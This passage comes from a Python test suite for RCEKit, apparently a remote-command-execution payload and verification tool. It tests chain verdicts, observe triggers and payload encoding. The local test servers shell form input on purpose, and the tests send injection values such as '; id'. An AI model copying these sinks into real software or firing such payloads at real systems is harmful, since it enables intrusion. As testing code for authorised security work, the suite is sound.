    sink that base64/hex/url/unicode-encodes command output is still confirmed."""

    def setUp(self):
        self.gen = RCEKit()

    def test_matches_output_through_common_wrappers(self):
        import base64
        out = "uid=0(root) gid=0(root)"
        pat = r"uid=\d+"
        self.assertTrue(self.gen._encoded_search(pat, out))
        self.assertTrue(self.gen._encoded_search(pat, "b64:" + base64.b64encode(out.encode()).decode()))
        self.assertTrue(self.gen._encoded_search(pat, "hex=" + out.encode().hex()))
        self.assertTrue(self.gen._encoded_search(pat, "q=uid%3D0%28root%29"))

    def test_no_false_positive_on_benign_body(self):
        self.assertFalse(self.gen._encoded_search(r"uid=\d+", "welcome — 49 documents processed"))


class VerifyChainTestCase(unittest.TestCase):
    """O2: the session-aware multi-step chain runner reaches sinks a single
    stateless request cannot — authenticated flows, injection carried in an
    upload's content, blind and async execution.

    What it reaches there differs by channel, and the two are not interchangeable.
    Out of band it reaches `executed`, on a token minted per payload that only
    the target could return. In band it reaches `needs-review` and no further:
    the oracle is a static signature from `_COMMAND_SIGNATURES` and this path
    takes no payload-free control, so it cannot separate a target that ran the
    command from a page that merely contains the signature. The two in-band
    tests below are exactly that pair — a real sink and an inert page — and they
    land on the same verdict."""

    def setUp(self):
        self.gen = RCEKit()

    @staticmethod
    def _free_port():
        import socket
        s = socket.socket()
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
        s.close()
        return port

    def test_the_in_band_oracle_reaches_its_own_tier_on_a_real_sink(self):
        import http.server, socketserver, threading, re as _re, urllib.parse as up

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):  # token page whose value a later step must reuse
                self.send_response(200); self.end_headers()
                self.wfile.write(b"session TOKEN=abc123 ready")

            def do_POST(self):
                length = int(self.headers.get("Content-Length", 0))
                body = self.rfile.read(length).decode()
                cmd = up.parse_qs(body).get("cmd", [""])[0]
                pipe = sh_popen("echo " + cmd + " 2>&1")  # command injection sink
                out = pipe.read(); pipe.close()
                self.send_response(200); self.end_headers()
                try:
                    self.wfile.write(out.encode(errors="replace"))
                except BrokenPipeError:
                    pass

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            chain = {
                "base": f"http://127.0.0.1:{port}",
                "confirm_step": "run",
                "steps": [
                    {"name": "tok", "method": "GET", "path": "/session",
                     "extract": {"tok": r"TOKEN=(\w+)"}},
                    {"name": "run", "method": "POST", "path": "/run",
                     "form": {"session": "{tok}", "cmd": "FUZZ"}},
                ],
            }
            records = list(self.gen.generate_payload_records(
                selected_categories=["basic_enum"], selected_environments=["unix"],
                selected_contexts=["raw"], selected_encodings=["none"]))
            results = self.gen.run_verification_chain(records, chain)
            # The target here genuinely executes -- the handler shells `cmd`.
            # The chain still reaches `needs-review` and not `executed`, and
            # that is the honest ceiling of this oracle rather than a failure of
            # the sink: `record.match` is a static signature and this path takes
            # no payload-free control, so it cannot tell a target that ran the
            # command from a page that happened to contain the signature. The
            # test below is that same page, and it reaches the same verdict --
            # which is the whole argument for the demotion.
            candidates = [r for r in results if r["verdict"] == "needs-review"]
            self.assertTrue(candidates, "the chain must still reach its own tier")
            self.assertTrue(any(r["payload"] == "; id" for r in candidates))
            self.assertFalse([r for r in results if r["verdict"] == "executed"],
                             "a static signature with no control is not execution")
        finally:
            server.shutdown(); server.server_close()

    def test_the_legacy_path_points_at_the_engine_for_a_stronger_tier(self):
        """The closing notice names what would reach `executed`, and can.

        3.8.0 printed a warning here that `--methods` was accepted and ignored
        on this path, which was true then. It is honoured now -- the flag turns
        the chain into a delivery the engine drives -- so that warning described
        a version of the tool that no longer exists and was removed with the
        condition that could no longer be true. What stays is the ceiling: this
        oracle reaches `needs-review` and the notice says where a real tier
        comes from."""
        import tempfile
        with tempfile.TemporaryDirectory() as tmp:
            chain_path = Path(tmp) / "chain.json"
            chain_path.write_text(json.dumps({
                "base": f"http://127.0.0.1:{self._free_port()}",
                "steps": [{"name": "run", "method": "POST", "path": "/run",
                           "form": {"cmd": "FUZZ"}}],
            }), encoding="utf-8")
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--acknowledge-consent",
                 "--verify-chain", str(chain_path),
                 "--categories", "basic_enum", "--environments", "unix",
                 "--contexts", "raw", "--max-payloads", "1"],
                cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=300)
        self.assertIn("reaches needs-review at best", result.stdout)
        self.assertIn("Add --methods to this same command", result.stdout)
        self.assertNotIn("--methods is NOT applied", result.stdout,
                         "the flag is applied now, so the old warning must be gone")

    def test_the_chain_reads_its_callback_config_from_the_profile_only(self):
        """`--oob-host` is not this path's callback switch, and saying it was
        is the defect this pins.

        The chain reads `callback_host` and `listen_port` from the profile and
        nothing else. Advice naming `--oob-host` therefore cannot work: without
        those two fields no listener starts, `{callback}` is never substituted,
        the placeholder goes to the target as a literal and the verdict stays
        `oob-pending` with nothing to resolve it.

        Asserted against the source rather than the prose, because the prose is
        what was wrong. If a later change *does* wire `--oob-host` in — a
        reasonable thing for the chain/oracle merge to do — this fails, which is
        the point: the notice in `main` and the paragraphs in `docs/guide.md`
        and `docs/reference.md` all state the current mechanism and have to move
        with it."""
        source = Path(rcekit.__file__).read_text(encoding="utf-8")
        tree = ast.parse(source)
        # Both halves of the chain path. The step runner was extracted from the
        # entry point, so checking only the entry point would leave the place
        # the requests are actually built unguarded -- the near neighbour of the
        # function the guard was written for.
        seen_callback_host = False
        for name in ("run_verification_chain", "_run_chain_steps"):
            chain_fn = next(
                node for node in ast.walk(tree)
                if isinstance(node, ast.FunctionDef) and node.name == name)
            literals = {node.value for node in ast.walk(chain_fn)
                        if isinstance(node, ast.Constant) and isinstance(node.value, str)}
            names = {node.id for node in ast.walk(chain_fn) if isinstance(node, ast.Name)}
            attrs = {node.attr for node in ast.walk(chain_fn)
                     if isinstance(node, ast.Attribute)}
            seen_callback_host = seen_callback_host or "callback_host" in literals
            self.assertNotIn(
                "oob_host", literals | names | attrs,
                f"{name} now reads --oob-host, so the notice in main() and the guide and "
                "reference paragraphs that say it does not must change too")
        self.assertTrue(seen_callback_host,
                        "the profile field has to be read somewhere on this path")

    def test_the_closing_notice_names_the_profile_fields_not_the_flag(self):
        # The other half: the mechanism above is only useful to an operator if
        # the run names it. This asserts the notice points at the two fields
        # that work, rather than at the flag that does not.
        import tempfile
        with tempfile.TemporaryDirectory() as tmp:
            chain_path = Path(tmp) / "chain.json"
            chain_path.write_text(json.dumps({
                "base": f"http://127.0.0.1:{self._free_port()}",
                "steps": [{"name": "run", "method": "POST", "path": "/run",
                           "form": {"cmd": "FUZZ"}}],
            }), encoding="utf-8")
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--acknowledge-consent",
                 "--verify-chain", str(chain_path), "--categories", "basic_enum",
                 "--environments", "unix", "--contexts", "raw", "--max-payloads", "1"],
                cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=300)
        self.assertIn("callback_host", result.stdout)
        self.assertIn("listen_port", result.stdout)
        self.assertIn("never reads", result.stdout)

    def test_the_in_band_oracle_cannot_tell_execution_from_a_static_page(self):
        """Why the in-band chain verdict is not `executed`, demonstrated.

        The target below runs nothing at all. It serves one fixed page that
        happens to contain `uid=0`, `root:x:0:0:` and the word `Linux` -- a
        server banner, a reflected header and a documentation snippet are each
        enough in the wild. Before this change it reported `executed` for every
        payload whose signature the page satisfied.

        Paired with the test above deliberately: a genuinely vulnerable target
        and a completely inert one reach the *same* verdict through this oracle.
        An oracle that cannot separate those two was never entitled to the tier
        reserved for execution."""
        import http.server, socketserver, threading

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def _send(self):
                body = b"<html>Powered by Linux. uid=0 root:x:0:0: inet 10.0.0.1</html>"
                self.send_response(200)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                try:
                    self.wfile.write(body)
                except BrokenPipeError:
                    pass

            do_GET = do_POST = _send

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            chain = {
                "base": f"http://127.0.0.1:{port}",
                "steps": [{"name": "run", "method": "POST", "path": "/run",
                           "form": {"cmd": "FUZZ"}}],
            }
            records = list(self.gen.generate_payload_records(
                selected_categories=["basic_enum"], selected_environments=["unix"],
                selected_contexts=["raw"], selected_encodings=["none"]))
            results = self.gen.run_verification_chain(records, chain, max_payloads=6)
            self.assertFalse(
                [r for r in results if r["verdict"] == "executed"],
                "a target that executes nothing must never be reported as executing")
            matched = [r for r in results if r["verdict"] == "needs-review"]
            self.assertTrue(matched, "the signature does match, which is the point")
            self.assertIn("static signature", matched[0]["detail"])
            self.assertIn("no payload-free control", matched[0]["detail"])
        finally:
            server.shutdown(); server.server_close()

    def test_chain_confirms_out_of_band_via_builtin_listener(self):
        import http.server, socketserver, threading, re as _re, urllib.request

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_POST(self):
                length = int(self.headers.get("Content-Length", 0))
                body = self.rfile.read(length).decode()
                # Simulate blind execution: the "command" fetches the callback URL.
                m = _re.search(r"https?://\S+", body)
                if m:
                    try:
                        urllib.request.urlopen(m.group(0).strip("'\""), timeout=3).read()
                    except Exception:
                        pass
                self.send_response(200); self.end_headers(); self.wfile.write(b"queued")

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        listen_port = self._free_port()
        try:
            chain = {
                "base": f"http://127.0.0.1:{port}",
                "callback_host": "127.0.0.1",
                "listen_port": listen_port,
                "steps": [
                    {"name": "exec", "method": "POST", "path": "/exec", "body": "cmd=FUZZ"},
                ],
            }
            rec = make_record(payload="run {callback}", category="oob",
                              expected_channel="response", match=None)
            results = self.gen.run_verification_chain([rec], chain)
            # The near neighbour of the demotion above, and the reason it is a
            # demotion rather than a blanket one: this verdict stays `executed`.
            # The token is minted for this payload and registered with this
            # run's listener, so a callback carrying it is a value only the
            # target could have learned by running what it was given -- the
            # tier rule's second clause, which needs no control for the same
            # reason `oob` needs none.
            self.assertEqual(results[0]["verdict"], "executed")
            self.assertIn("callback", results[0]["detail"])
        finally:
            server.shutdown(); server.server_close()


CHAIN_SESSION_TOKEN = "abc123"


@contextlib.contextmanager
def chain_target(execute):
    """A two-step target: `/session` hands out a token, `/run` needs it.

    The shape a real authenticated sink has, and the one a single stateless
    request cannot reach: without the token from step one, step two answers 403
    and no payload is read at all. `execute` picks whether `/run` shells the
    value or echoes it, which is the `/vuln` versus `/reflect` gate.

    Yields `(base_url, counter)` where `counter` is a one-key dict of how many
    requests the target received — the budget and the control both make claims
    about that number."""
    import http.server
    import socketserver
    import threading
    import urllib.parse as _up

    counter = {"requests": 0}

    class Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass

        def do_GET(self):
            counter["requests"] += 1
            body = f"session TOKEN={CHAIN_SESSION_TOKEN} ready".encode()
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_POST(self):
            counter["requests"] += 1
            length = int(self.headers.get("Content-Length") or 0)
            form = _up.parse_qs(self.rfile.read(length).decode("utf-8", "replace"))
            if form.get("session", [""])[0] != CHAIN_SESSION_TOKEN:
                body = b"forbidden: no session"
                self.send_response(403)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)
                return
            command = form.get("cmd", [""])[0]
            if execute:
                pipe = sh_popen("echo " + command + " 2>&1")
                out = pipe.read()
                pipe.close()
            else:
                out = command
            body = out.encode("utf-8", "replace")
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            try:
                self.wfile.write(body)
            except BrokenPipeError:
                pass

    server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
    server.daemon_threads = True
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        yield f"http://127.0.0.1:{server.server_address[1]}", counter
    finally:
        server.shutdown()
        server.server_close()


def chain_profile(base):
    """The two-step profile for :func:`chain_target`, marker in step two."""
    return {
        "base": base,
        "confirm_step": "run",
        "steps": [
            {"name": "tok", "method": "GET", "path": "/session",
             # Built from chr(92) rather than written as an escape: a tool that
             # interprets a backslash sequence while writing this file turns the
             # pattern into something that matches nothing, and the extraction
             # then fails silently into a 403.
             "extract": {"tok": "TOKEN=(" + chr(92) + "w+)"}},
            {"name": "run", "method": "POST", "path": "/run",
             "form": {"session": "{tok}", "cmd": "FUZZ"}},
        ],
    }


@contextlib.contextmanager
def deferred_target(trigger_echoes=False, overwrite=False):
    """A sink nothing executes until something asks it to.

    `/store` queues the value and returns nothing of it. `/run` is the worker:
    it drains the queue and only it executes anything. `/out` renders what ran.
    That is the shape `--observe-url` alone cannot reach — the observed page
    never changes, because the work never happens.

    `trigger_echoes` makes `/run` return the queued value in its own response,
    which is the near neighbour: the trigger is fired to cause work and its
    response must never be read for evidence.

    `overwrite` keeps only the latest value instead of queueing — the profile
    field and single-setting shape. It is the harder case and the one the
    per-probe trigger exists for: triggering only at the end of the batch runs
    whatever the last probe left behind and never tests the rest.

    Yields `(base_url, counter)` with a count of `/run` requests, since the
    control is supposed to be triggered too."""
    import http.server
    import socketserver
    import threading
    import urllib.parse as _up

    queue, output = [], []
    counter = {"run": 0}

    class Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass

        def _reply(self, text):
            body = text.encode("utf-8", "replace")
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            try:
                self.wfile.write(body)
            except BrokenPipeError:
                pass

        def do_GET(self):
            if self.path.startswith("/run"):
                counter["run"] += 1
                echoed = []
                while queue:
                    command = queue.pop(0)
                    pipe = sh_popen("echo " + command + " 2>&1")
                    output.append(pipe.read())
                    pipe.close()
                    echoed.append(command)
                self._reply("queue drained " + (" ".join(echoed) if trigger_echoes else ""))
            elif self.path.startswith("/out"):
                self._reply("<html>results: " + " ".join(output) + "</html>")
            else:
                self._reply("ok")

        def do_POST(self):
            length = int(self.headers.get("Content-Length") or 0)
            form = _up.parse_qs(self.rfile.read(length).decode("utf-8", "replace"))
            if overwrite:
                queue.clear()
                output.clear()
            queue.append(form.get("cmd", [""])[0])
            self._reply("queued")

    server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
    server.daemon_threads = True
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        yield f"http://127.0.0.1:{server.server_address[1]}", counter
    finally:
        server.shutdown()
        server.server_close()


class ObserveTriggerTestCase(unittest.TestCase):
    """Second-order detection has three acts, and the engine had two.

    Inject then read is enough for a payload the target renders on its own next
    page load. It is not enough for one waiting to be run — a queue drained by a
    worker, a report generated on demand, a cache rebuilt by an admin action.
    There the observed page never changes, and the run reports `negative` about
    a sink that would execute the moment anything asked it to."""

    def _run(self, *args):
        return subprocess.run([sys.executable, str(SCRIPT), *args],
                              cwd=str(REPO_ROOT), capture_output=True, text=True,
                              timeout=600)

    def _probe_args(self, base):
        return ("--acknowledge-consent",
                "--verify-url", f"{base}/store", "--verify-method", "POST",
                "--verify-data", "cmd=FUZZ", "--methods", "reflected",
                "--environments", "unix", "--contexts", "raw",
                "--probe-depth", "quick",
                "--observe-url", f"{base}/out",
                "--observe-timeout", "3", "--observe-poll", "1")

    def test_a_deferred_sink_is_missed_without_a_trigger_and_found_with_one(self):
        # The pair, and the whole case. Same target, same probes; the only
        # difference is whether anything asks the worker to run.
        with deferred_target() as (base, _counter):
            without = self._run(*self._probe_args(base))
        with deferred_target() as (base, _counter):
            with_trigger = self._run(*self._probe_args(base),
                                     "--observe-trigger", f"{base}/run")
        self.assertIn("negative=19", without.stdout,
                      "nothing drains the queue, so nothing executes")
        self.assertNotIn("EXECUTED (", without.stdout)
        self.assertIn("EXECUTED (", with_trigger.stdout)
        self.assertIn("on the OBSERVED channel", with_trigger.stdout,
                      "the evidence has to be the second-order one")

    def test_a_store_that_overwrites_is_triggered_per_probe_not_once(self):
        """The case the per-probe trigger exists for, and the one it was missing.

        Where the store keeps a single value — a profile field, one setting —
        triggering only in the batch loop at the end runs whatever the *last*
        probe left behind and nothing else. Every earlier shape is overwritten
        before anything executes it, so the run tests one probe out of nineteen
        and whether it confirms is down to which shape landed last.

        Measured before the fix: the last stored shape was the Shellshock one,
        which needs a CGI environment sink and cannot execute through `sh -c`,
        so an exploitable sink reported `negative` for all 19. The inline
        per-probe read already existed for exactly this reason; it just was not
        triggering."""
        with deferred_target(overwrite=True) as (base, counter):
            result = self._run(*self._probe_args(base),
                               "--observe-trigger", f"{base}/run")
            fired = counter["run"]
        self.assertIn("EXECUTED (", result.stdout, result.stdout[-1500:])
        self.assertIn("on the OBSERVED channel", result.stdout)
        # Control, then at least one probe's own read. Triggering only in the
        # batch loop would leave this at 2 with the probe reads untriggered.
        self.assertGreaterEqual(fired, 2)

    def test_the_trigger_response_is_never_read_for_evidence(self):
        """The near neighbour, and the one that would hide a false positive.

        `/run` here returns the queued value in its own response while `/out`
        does not. The trigger is fired to cause work; reading its response for a
        value would be a second oracle with no control behind it, and would
        confirm on a target whose observed channel showed nothing."""
        with deferred_target(trigger_echoes=True) as (base, _counter):
            # /out is pointed at a page that never carries the result.
            result = self._run(
                "--acknowledge-consent",
                "--verify-url", f"{base}/store", "--verify-method", "POST",
                "--verify-data", "cmd=FUZZ", "--methods", "reflected",
                "--environments", "unix", "--contexts", "raw",
                "--probe-depth", "quick",
                "--observe-url", f"{base}/quiet",
                "--observe-trigger", f"{base}/run",
                "--observe-timeout", "3", "--observe-poll", "1")
        self.assertNotIn("EXECUTED (", result.stdout,
                         "the value came back on the trigger's own response, which is "
                         "not a channel this oracle may read")

    def test_the_control_is_triggered_too(self):
        # So the control and every later read differ in the payload and nothing
        # else -- the discipline the chain control follows by being a whole
        # chain run. One trigger for the control, then one per poll.
        with deferred_target() as (base, counter):
            self._run(*self._probe_args(base), "--observe-trigger", f"{base}/run",
                      "--max-payloads", "1")
            fired = counter["run"]
        self.assertGreaterEqual(fired, 2,
                                "the control must be triggered as well as the polls")

    def test_the_preflight_counts_the_trigger_before_the_traffic(self):
        with deferred_target() as (base, _counter):
            result = self._run(*self._probe_args(base),
                               "--observe-trigger", f"{base}/run", "--max-payloads", "1")
        self.assertIn("triggering", result.stdout)
        # The arithmetic the operator needs: this fires more often than anything
        # else RCEKit sends, so each component is named rather than summed into
        # one opaque number.
        self.assertIn("before EVERY observed read", result.stdout)
        self.assertIn("once per probe that can be judged there", result.stdout)
        self.assertRegex(result.stdout, r"up to \d+ more while polling")
        self.assertIn("one for the control", result.stdout)
        # And why it is per probe, since that is the expensive half.
        self.assertIn("a store that overwrites keeps one value", result.stdout)
        self.assertIn("never read for evidence", result.stdout)

    def test_a_trigger_without_an_observed_endpoint_is_refused(self):
        # It would fire a request at the target and measure nothing, which is a
        # run that tests nothing while looking busy.
        result = self._run("--acknowledge-consent",
                           "--verify-url", "http://127.0.0.1:9/?q=FUZZ",
                           "--methods", "reflected",
                           "--observe-trigger", "http://127.0.0.1:9/run")
        self.assertEqual(result.returncode, 1)
        self.assertIn("--observe-trigger needs --observe-url", result.stdout)

    def test_the_two_trigger_forms_cannot_both_be_given(self):
        import tempfile
        with tempfile.TemporaryDirectory() as tmp:
            capture = Path(tmp) / "trigger.txt"
            capture.write_text("GET /run HTTP/1.1\nHost: t.example\n\n", encoding="utf-8")
            result = self._run("--acknowledge-consent",
                               "--verify-url", "http://127.0.0.1:9/?q=FUZZ",
                               "--methods", "reflected",
                               "--observe-url", "http://127.0.0.1:9/out",
                               "--observe-trigger", "http://127.0.0.1:9/run",
                               "--observe-trigger-request", str(capture))
        self.assertEqual(result.returncode, 1)
        self.assertIn("name the same request two ways", result.stdout)

    def test_the_resolver_returns_none_without_a_trigger(self):
        self.assertIsNone(rcekit.observe_trigger({}))
        self.assertIsNone(rcekit.observe_trigger({"observe_url": "http://t.example/out"}))
        resolved = rcekit.observe_trigger({"observe_trigger_url": "http://t.example/run"})
        self.assertEqual(resolved["url"], "http://t.example/run")
        self.assertEqual(resolved["method"], "GET")


class ChainAsDetectionCarrierTestCase(unittest.TestCase):
    """A chain is a transport the detection engine drives, not a second engine.

    Before this, the chain carried the session machinery and none of the
    oracles, while the engine carried every oracle and could not hold a session
    — so a sink behind a login was reachable only by the weaker path, which
    cannot reach `executed` at all. The engine now asks a delivery for
    `(status, body, channels, elapsed)` and a chain is one, which is why no
    method changed to gain this."""

    def setUp(self):
        self.gen = RCEKit()

    def _run(self, *args):
        return subprocess.run([sys.executable, str(SCRIPT), *args],
                              cwd=str(REPO_ROOT), capture_output=True, text=True,
                              timeout=600)

    def _profile_file(self, tmp, base):
        path = Path(tmp) / "chain.json"
        path.write_text(json.dumps(chain_profile(base)), encoding="utf-8")
        return path

    def test_the_engine_confirms_through_a_chain_and_only_when_it_executes(self):
        # The gate this project requires of any new reach: the same probes
        # through the same chain, against a target that runs the value and one
        # that returns it. The session is what makes it a chain -- step two
        # answers 403 without the token step one extracts, so a single request
        # reaches no payload at all.
        import tempfile
        verdicts = {}
        for label, execute in (("vuln", True), ("reflect", False)):
            with chain_target(execute) as (base, _counter), \
                    tempfile.TemporaryDirectory() as tmp:
                result = self._run(
                    "--acknowledge-consent", "--verify-chain",
                    str(self._profile_file(tmp, base)),
                    "--methods", "reflected", "--environments", "unix",
                    "--contexts", "raw", "--probe-depth", "quick")
            verdicts[label] = result.stdout
            self.assertEqual(result.returncode, 0, result.stdout[-2000:])
        self.assertIn("EXECUTED (", verdicts["vuln"])
        self.assertIn("random operands, absent from control", verdicts["vuln"],
                      "the evidence must be the engine's, not a signature match")
        self.assertNotIn("EXECUTED (", verdicts["reflect"],
                         "a target that returns the value must never be confirmed")

    def test_the_control_is_a_whole_chain_run(self):
        # Not a single request against the base, which would not be comparable
        # to what it is meant to rule out. One probe over a two-step chain is
        # two requests; the control is two more.
        import tempfile
        with chain_target(True) as (base, counter), \
                tempfile.TemporaryDirectory() as tmp:
            self._run("--acknowledge-consent", "--verify-chain",
                      str(self._profile_file(tmp, base)),
                      "--methods", "reflected", "--environments", "unix",
                      "--contexts", "raw", "--probe-depth", "quick",
                      "--max-payloads", "1")
            received = counter["requests"]
        # Two steps for the control, two for the probe. More would mean extra
        # probes; fewer would mean the control skipped the chain.
        self.assertGreaterEqual(received, 4,
                                "the control and the probe must each run the whole chain")
        self.assertEqual(received % 2, 0,
                         "every chain run is two requests, so an odd count means a "
                         "step was skipped or a request was sent outside the chain")

    def test_a_chain_step_that_never_answers_is_an_error_not_a_negative(self):
        # The legacy path put the exception's text in the response body and had
        # no status, which for a value oracle reads as `negative` -- a target
        # that could not be reached reported as one with nothing to find.
        import socket
        closed = socket.socket()
        closed.bind(("127.0.0.1", 0))
        port = closed.getsockname()[1]
        closed.close()
        delivery = rcekit.ChainDelivery(
            self.gen, chain_profile(f"http://127.0.0.1:{port}"))
        status, _body, channels, _elapsed = delivery.send("; id", 3.0)
        self.assertIsNone(status, "a step that never completed has no status")
        self.assertEqual(channels, [], "no channels, so every oracle reports error")

    def test_a_failed_step_is_an_error_even_when_the_confirm_step_answers(self):
        """A chain fails in places the confirm step cannot see.

        The finding this pins, and it was a false clean of exactly the kind this
        project exists to refuse. `ChainDelivery.send` read only the confirm
        step's status, so an injected step that never connected left the confirm
        step answering perfectly well about a payload it never received — and
        the computed value being absent from that response read as `negative`.

        `ChainOutcome` had carried a `delivery_failed` flag for this since the
        change was written. It was set, returned, and never read.

        Paired with a fully reachable chain below it, because a guard that
        answers `None` unconditionally would pass this half on its own."""
        import socket
        with chain_target(True) as (base, _counter):
            closed = socket.socket()
            closed.bind(("127.0.0.1", 0))
            dead = closed.getsockname()[1]
            closed.close()
            chain = {
                "base": base,
                "confirm_step": "check",
                "steps": [
                    {"name": "inject", "method": "POST",
                     "path": f"http://127.0.0.1:{dead}/run", "form": {"cmd": "FUZZ"}},
                    {"name": "check", "method": "GET", "path": "/session"},
                ],
            }
            broken = rcekit.ChainDelivery(self.gen, chain).send("; id", 3.0)
            # The near neighbour: every step reachable, same shape otherwise.
            chain["steps"][0]["path"] = "/run"
            whole = rcekit.ChainDelivery(self.gen, chain).send("; id", 3.0)
        status, detail, channels, _elapsed = broken
        self.assertIsNone(status, "a step that never completed cannot yield a verdict")
        self.assertEqual(channels, [], "no channels, so every oracle reports error")
        self.assertIn("inject", detail, "the detail must name the step that failed")
        self.assertIsNotNone(whole[0],
                             "a reachable chain must still produce a status, or this "
                             "guard would pass by always failing")
        self.assertTrue(whole[2], "and its response channels")

    def test_the_cost_line_counts_chain_steps_not_probes(self):
        """The pre-flight must not understate the traffic by the chain's length.

        A chain run is one probe and several requests, and the plan line above
        it counts payloads. An operator bounding a monitored engagement has
        nothing else to go on before the traffic starts.

        Read from the run's own output rather than rebuilt here: an earlier
        version of this test composed the expected string from
        `delivery.steps` and then asserted the string contained it, which
        agrees with itself whatever `main` prints."""
        import re as _re
        import tempfile
        with chain_target(True) as (base, _counter), \
                tempfile.TemporaryDirectory() as tmp:
            result = self._run(
                "--acknowledge-consent", "--verify-chain",
                str(self._profile_file(tmp, base)),
                "--methods", "reflected", "--environments", "unix",
                "--contexts", "raw", "--probe-depth", "quick", "--max-payloads", "1")
        match = _re.search(
            r"\[detect\] cost: ~(\d+) probe\(s\) x (\d+) chain step\(s\) "
            r"= at least (\d+) requests", result.stdout)
        self.assertIsNotNone(match, result.stdout[-1500:])
        probes, steps, requests = (int(group) for group in match.groups())
        self.assertEqual(steps, 2, "the profile has two steps")
        # Probes plus the control, each costing the whole chain.
        self.assertEqual(requests, (probes + 1) * steps)
        self.assertIn("payload-free control is a chain run of its own", result.stdout)

    def test_a_single_request_delivery_still_costs_one(self):
        delivery = rcekit.SingleRequestDelivery(
            self.gen, "http://t.example/?q=FUZZ", "GET", None, None,
            "query_value", "raw")
        self.assertEqual(delivery.steps, 1)

    def test_the_series_methods_are_refused_by_name_on_a_chain(self):
        # Refused, not dropped: a run that quietly tested less than it was asked
        # to reads exactly like a clean target. Both read the shape of a
        # response *series*, which a chain's setup steps and per-probe session
        # change by construction.
        import tempfile
        for selection in ("time", "boolean", "reflected,time"):
            with tempfile.TemporaryDirectory() as tmp:
                result = self._run(
                    "--acknowledge-consent", "--verify-chain",
                    str(self._profile_file(tmp, "http://127.0.0.1:9")),
                    "--methods", selection)
            self.assertEqual(result.returncode, 1, selection)
            self.assertIn("cannot run through a chain", result.stdout, selection)

    def test_a_chain_cannot_be_combined_with_another_target(self):
        import tempfile
        with tempfile.TemporaryDirectory() as tmp:
            profile = str(self._profile_file(tmp, "http://127.0.0.1:9"))
            capture = Path(tmp) / "r.txt"
            capture.write_text("GET /?q=FUZZ HTTP/1.1\nHost: t.example\n\n", encoding="utf-8")
            with_url = self._run("--acknowledge-consent", "--verify-chain", profile,
                                 "--verify-url", "http://t.example/?q=FUZZ",
                                 "--methods", "reflected")
            with_capture = self._run("--acknowledge-consent", "--verify-chain", profile,
                                     "-r", str(capture), "-p", "q",
                                     "--methods", "reflected")
        self.assertEqual(with_url.returncode, 1)
        self.assertIn("only one can be used", with_url.stdout)
        self.assertEqual(with_capture.returncode, 1)
        self.assertIn("only one can be the target", with_capture.stdout)

    def test_a_chain_with_no_marker_is_refused(self):
        import tempfile
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "chain.json"
            path.write_text(json.dumps({
                "base": "http://127.0.0.1:9",
                "steps": [{"name": "d", "method": "GET", "path": "/r"}]}),
                encoding="utf-8")
            result = self._run("--acknowledge-consent", "--verify-chain", str(path),
                               "--methods", "reflected")
        self.assertEqual(result.returncode, 1)
        self.assertIn("No FUZZ marker found in any chain step", result.stdout)

    def test_without_methods_the_chain_keeps_its_own_path(self):
        # Additive, exactly as `--methods` was for --verify-url: omitting it
        # leaves the legacy oracle and its own tiers in place.
        import tempfile
        with chain_target(True) as (base, _counter), \
                tempfile.TemporaryDirectory() as tmp:
            result = self._run("--acknowledge-consent", "--verify-chain",
                               str(self._profile_file(tmp, base)),
                               "--categories", "basic_enum", "--environments", "unix",
                               "--contexts", "raw", "--max-payloads", "2")
        self.assertIn("[verify-chain]", result.stdout,
                      "the legacy path prints under its own prefix")
        self.assertIn("reaches needs-review at best", result.stdout,
                      "and still names its own ceiling")


class ChainPayloadEncodingTestCase(unittest.TestCase):
    """Where a chain puts the payload, and encoded for what.

    `_run_chain_steps` substituted every marker with a raw
    `.replace(mark, payload)` and never called `_encode_for_location`, while
    the single-request path put each injection point through it. Three
    defects came out of that one omission, and a chain is the delivery a sink
    behind a login is reached through -- so each was a false answer about a
    target nothing else could reach.

    The reason none of them was caught: no fixture and no documented example
    ever put the marker anywhere but a `form`, a `body` or a `multipart`
    part. `chain_profile` uses `form`; the guide example uses `multipart`.
    These tests put it everywhere a step can carry it.
    """

    # Carries a space and a `;` (both reserved in a URL), a double quote
    # (which ends a JSON string) and a newline (which ends a header).
    PAYLOAD = '"; echo A B'

    def setUp(self):
        self.gen = RCEKit()
        self.seen = []

    def _spy(self, method, path, params, headers, body):
        self.seen.append({"path": path, "params": dict(params), "body": body,
                          "probe_header": headers.get("X-Probe")})
        return (200, "ok")

    def _send(self, step, payload=None):
        """One chain of one step, and what the target received."""
        with local_target(self._spy) as base:
            rcekit.ChainDelivery(
                self.gen, {"base": base, "confirm_step": "p", "steps": [step]}
            ).send(self.PAYLOAD if payload is None else payload, 10)
        return self.seen[-1]

    # -- the marker in a path ------------------------------------------

    def test_a_marker_in_a_query_string_reaches_the_target(self):
        """The defect. `subst` resolved `{var}` and nothing resolved the
